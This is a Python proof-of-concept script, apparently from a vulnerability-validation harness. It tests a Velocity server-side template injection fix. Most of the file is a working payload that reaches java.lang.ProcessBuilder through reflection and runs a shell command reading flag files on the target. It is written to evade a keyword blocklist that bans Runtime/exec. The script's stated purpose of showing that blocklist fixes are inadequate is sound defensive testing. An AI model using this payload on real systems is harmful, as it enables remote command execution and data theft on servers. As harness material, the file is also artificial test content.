"""Variant (class: server-side template injection, CWE-1336).

Same sink and entry point as the PoC, but the injected template reaches a process through
``java.lang.ProcessBuilder`` instead of ``Runtime.getRuntime().exec``. This defeats a
payload-blocklist fix that only bans the ``Runtime`` / ``getRuntime`` / ``exec`` tokens: the
template never names them, yet the command still runs and the run's flag file is read into the
response. It proves the fix must remove the evaluation of request data, not block keywords.

Contract: as ``poc_target.py`` (argv[1] = edge URL; ARES_RUN_FLAG = fresh flag; verdict is the
last stdout line + exit code; the flag is never printed).
"""
import os
import sys
import urllib.error
import urllib.parse
import urllib.request

flag = os.environ["ARES_RUN_FLAG"]
base = sys.argv[1].rstrip("/")

# ProcessBuilder(List<String>) command; the Velocity list literal [...] is a java.util.List.
payload = (
    '#set($s="")\n'
    '#set($sc=$s.getClass())\n'
    '#set($listC=$sc.forName("java.util.List"))\n'
    '#set($isC=$sc.forName("java.io.InputStream"))\n'
    '#set($rC=$sc.forName("java.io.Reader"))\n'
    '#set($isrC=$sc.forName("java.io.InputStreamReader"))\n'
    '#set($brC=$sc.forName("java.io.BufferedReader"))\n'
    '#set($colC=$sc.forName("java.util.stream.Collectors"))\n'
    '#set($sysC=$sc.forName("java.lang.System"))\n'
    '#set($pbC=$sc.forName("java.lang.ProcessBuilder"))\n'
    '#set($cmd=["/bin/sh","-c","cat /flag*.txt"])\n'
    '#set($pb=$pbC.getConstructor($listC).newInstance($cmd))\n'
    '#set($process=$pb.start())\n'
    '#set($void=$process.waitFor())\n'
    '#set($is=$process.getInputStream())\n'
    '#set($isr=$isrC.getConstructor($isC).newInstance($is))\n'
    '#set($br=$brC.getConstructor($rC).newInstance($isr))\n'
    '#set($out=$br.lines().collect($colC.joining($sysC.lineSeparator())))\n'
    '$out\n'
)

req = urllib.request.Request(base + "/",
                             data=urllib.parse.urlencode({"text": payload}).encode())
try:
    body = urllib.request.urlopen(req, timeout=25).read().decode("utf-8", "replace")  # noqa: S310
except urllib.error.HTTPError as exc:
    body = exc.read().decode("utf-8", "replace")
except Exception:  # noqa: BLE001
    print("inconclusive")
    sys.exit(2)

if flag in body:
    print("reproduced")
    sys.exit(0)
print("not_reproduced")
sys.exit(1)
